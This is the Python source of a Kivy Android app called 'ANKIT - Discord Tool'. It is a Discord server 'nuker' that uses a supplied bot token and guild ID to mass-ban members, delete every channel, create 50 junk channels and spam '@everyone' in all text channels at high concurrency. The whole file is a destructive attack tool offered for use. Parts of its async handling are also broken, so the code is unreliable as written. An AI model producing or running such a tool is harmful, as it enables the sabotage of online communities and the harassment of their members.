#!/usr/bin/env python3
"""
ANKIT - Discord Tool (Android GUI Version)
"""

import asyncio
import os
import sys
from typing import Optional

# Try importing discord, if not installed, install it
try:
    import discord
    from discord import Intents
except ImportError:
    # This might fail in some environments, but usually Pydroid handles pip
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "discord.py"])
    import discord
    from discord import Intents

# Kivy Imports for GUI
from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.button import Button
from kivy.uix.scrollview import ScrollView
from kivy.core.window import Window
from kivy.utils import get_color_from_hex
from kivy.clock import Clock

# Colors (Dark Neon Theme)
BG_COLOR = get_color_from_hex('#121212')      # Dark Background
ACCENT_COLOR = get_color_from_hex('#00FF41')   # Neon Green
TEXT_COLOR = get_color_from_hex('#E0E0E0')     # Light Text
BUTTON_BG = get_color_from_hex('#1F1F1F')      # Button BG
BUTTON_FG = get_color_from_hex('#00FF41')      # Button Text

class AnkitToolApp(App):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.bot_instance = None
        self.guild_id = None
        self.token = None
        self.is_running = False
        
    def build(self):
        Window.clearcolor = BG_COLOR
        
        root = BoxLayout(orientation='vertical', padding=10, spacing=10)
        
        # Title
        title = Label(text="🔥 ANKIT TOOL 🔥", font_size=24, color=ACCENT_COLOR, size_hint_y=0.1)
        root.add_widget(title)
        
        # Inputs
        input_layout = BoxLayout(orientation='vertical', size_hint_y=0.25, spacing=5)
        
        self.token_input = TextInput(hint_text="Enter Bot Token", multiline=False, text="", password=True, background_color=(0.12, 0.12, 0.12, 1), foreground_color=TEXT_COLOR)
        self.guild_input = TextInput(hint_text="Enter Guild ID", multiline=False, text="", background_color=(0.12, 0.12, 0.12, 1), foreground_color=TEXT_COLOR)
        
        input_layout.add_widget(self.token_input)
        input_layout.add_widget(self.guild_input)
        root.add_widget(input_layout)
        
        # Buttons Layout
        btn_layout = BoxLayout(orientation='horizontal', size_hint_y=0.15, spacing=5)
        
        self.btn_connect = Button(text="CONNECT", size_hint_x=0.5, background_color=(0.2, 0.2, 0.2, 1), color=ACCENT_COLOR)
        self.btn_connect.bind(on_press=self.connect_bot)
        
        self.btn_status = Label(text="Status: Disconnected", color=ACCENT_COLOR, size_hint_x=0.5, valign='middle')
        
        btn_layout.add_widget(self.btn_connect)
        btn_layout.add_widget(self.btn_status)
        root.add_widget(btn_layout)
        
        # Action Buttons
        actions = [
            ("Mass Ban", self.action_mass_ban),
            ("Delete Channels", self.action_delete_ch),
            ("Create Channels", self.action_create_ch),
            ("Spam All", self.action_spam_all)
        ]
        
        action_layout = BoxLayout(orientation='vertical', size_hint_y=0.3, spacing=5)
        for name, func in actions:
            btn = Button(text=name, size_hint_y=0.25, background_color=BUTTON_BG, color=BUTTON_FG)
            btn.bind(on_press=func)
            action_layout.add_widget(btn)
        root.add_widget(action_layout)
        
        # Log Output
        log_label = Label(text="Logs:", size_hint_y=0.05, color=ACCENT_COLOR)
        root.add_widget(log_label)
        
        self.log_output = ScrollView()
        self.log_label_inner = Label(text="", markup=True, size_hint_y=None)
        self.log_label_inner.bind(texture_size=self.log_label_inner.setter('size'))
        self.log_output.add_widget(self.log_label_inner)
        root.add_widget(self.log_output)
        
        return root

    def log_msg(self, msg):
        self.log_label_inner.text += f"[{msg}]\n"
        # Auto scroll to bottom
        self.log_output.scroll_y = 0

    def connect_bot(self, instance):
        token = self.token_input.text.strip()
        guild_id_str = self.guild_input.text.strip()
        
        if not token or not guild_id_str:
            self.log_msg("ERROR: Token and Guild ID required!")
            return
            
        try:
            self.guild_id = int(guild_id_str)
            self.token = token
            self.btn_status.text = "Connecting..."
            self.btn_connect.disabled = True
            
            # Run async connection
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            
            try:
                loop.run_until_complete(self._connect_async(token, self.guild_id))
            finally:
                loop.close()
                
        except ValueError:
            self.log_msg("ERROR: Invalid Guild ID")
            self.btn_connect.disabled = False
        except Exception as e:
            self.log_msg(f"Error: {e}")
            self.btn_connect.disabled = False

    async def _connect_async(self, token, gid):
        intents = Intents.default()
        intents.members = True
        intents.guilds = True
        intents.message_content = True
        
        class AnkitBot(discord.Client):
            def __init__(self, *args, **kwargs):
                super().__init__(intents=intents, *args, **kwargs)
                self.target_guild_id = gid
                self.guild = None
                self.ready_event = asyncio.Event()

            async def on_ready(self):
                self.guild = self.get_guild(gid)
                if self.guild:
                    self.ready_event.set()
                else:
                    self.ready_event.set() # Signal done even if not found

        bot = AnkitBot()
        await bot.start(token)
        await bot.wait_until_ready()
        
        self.bot_instance = bot
        self.app_ref = self  # Reference to app to update UI
        
        # Check guild
        if bot.guild:
            self.update_ui(f"Connected to {bot.guild.name} ({len(bot.guild.members)} members)")
        else:
            self.update_ui("Connected but Guild not found? Check ID.")
            
        self.btn_status.text = "Connected"
        self.btn_connect.text = "RECONNECT"
        self.btn_connect.disabled = False

    def update_ui(self, msg):
        self.log_msg(msg)

    def action_mass_ban(self, instance):
        if not self.bot_instance or not self.bot_instance.guild:
            self.log_msg("Not connected or no guild access")
            return
        asyncio.ensure_future(self._mass_ban())

    async def _mass_ban(self):
        bot = self.bot_instance
        guild = bot.guild
        self.log_msg("[*] Fetching members...")
        
        members = list(guild.members)
        if len(members) < guild.member_count * 0.8:
            members = [m async for m in guild.fetch_members(limit=None)]
            
        me = guild.me
        ban_list = [
            m for m in members
            if m.id != me.id
            and m.id != guild.owner_id
            and me.top_role > m.top_role
        ]
        
        self.log_msg(f"[+] Found {len(ban_list)} targets")
        if not ban_list:
            self.log_msg("[!] Nothing to ban")
            return
            
        # Simple confirmation simulation (in real app, add a popup)
        self.log_msg("[*] Starting Ban...")
        ok = fail = 0
        sem = asyncio.Semaphore(200)
        
        async def ban_one(m):
            nonlocal ok, fail
            async with sem:
                try:
                    await m.ban(reason="ANKIT", delete_message_days=0)
                    ok += 1
                    if ok % 10 == 0: # Log every 10th to avoid spamming UI
                        self.log_msg(f"[BAN] {m.name}")
                except Exception as e:
                    fail += 1
                    
        await asyncio.gather(*(ban_one(m) for m in ban_list))
        self.log_msg(f"[+] Done | OK:{ok} Fail:{fail}")

    def action_delete_ch(self, instance):
        if not self.bot_instance or not self.bot_instance.guild:
            self.log_msg("Not connected")
            return
        asyncio.ensure_future(self._delete_channels())

    async def _delete_channels(self):
        bot = self.bot_instance
        guild = bot.guild
        channels = list(guild.channels)
        self.log_msg(f"[+] Found {len(channels)} channels")
        
        self.log_msg("[*] Deleting all...")
        ok = fail = 0
        sem = asyncio.Semaphore(200)
        
        async def del_one(ch):
            nonlocal ok, fail
            async with sem:
                try:
                    await ch.delete(reason="ANKIT")
                    ok += 1
                except Exception as e:
                    fail += 1
                    
        await asyncio.gather(*(del_one(c) for c in channels))
        self.log_msg(f"[+] Done | OK:{ok} Fail:{fail}")

    def action_create_ch(self, instance):
        # For simplicity, creating 50 'ankit' channels
        if not self.bot_instance or not self.bot_instance.guild:
            self.log_msg("Not connected")
            return
        asyncio.ensure_future(self._create_channels())

    async def _create_channels(self):
        bot = self.bot_instance
        guild = bot.guild
        self.log_msg("[*] Creating 50 channels...")
        ok = fail = 0
        sem = asyncio.Semaphore(200)
        
        async def create_one(_):
            nonlocal ok, fail
            async with sem:
                try:
                    ch = await guild.create_text_channel("ankit", reason="ANKIT")
                    ok += 1
                except Exception as e:
                    fail += 1
                    
        await asyncio.gather(*(create_one(i) for i in range(50)))
        self.log_msg(f"[+] Done | Created: {ok}")

    def action_spam_all(self, instance):
        if not self.bot_instance or not self.bot_instance.guild:
            self.log_msg("Not connected")
            return
        asyncio.ensure_future(self._spam_all())

    async def _spam_all(self):
        bot = self.bot_instance
        guild = bot.guild
        text_channels = [c for c in guild.text_channels if c.permissions_for(guild.me).send_messages]
        
        self.log_msg(f"[+] Spamming {len(text_channels)} channels...")
        sent = 0
        sem = asyncio.Semaphore(200)
        
        async def send_msg(c):
            nonlocal sent
            async with sem:
                try:
                    await c.send("@everyone ANKIT SPAM")
                    sent += 1
                except: pass
                
        tasks = [send_msg(c) for c in text_channels]
        await asyncio.gather(*tasks)
        self.log_msg(f"[+] Sent: {sent}")

if __name__ == '__main__':
    # Run the Kivy App
    AnkitToolApp().run()
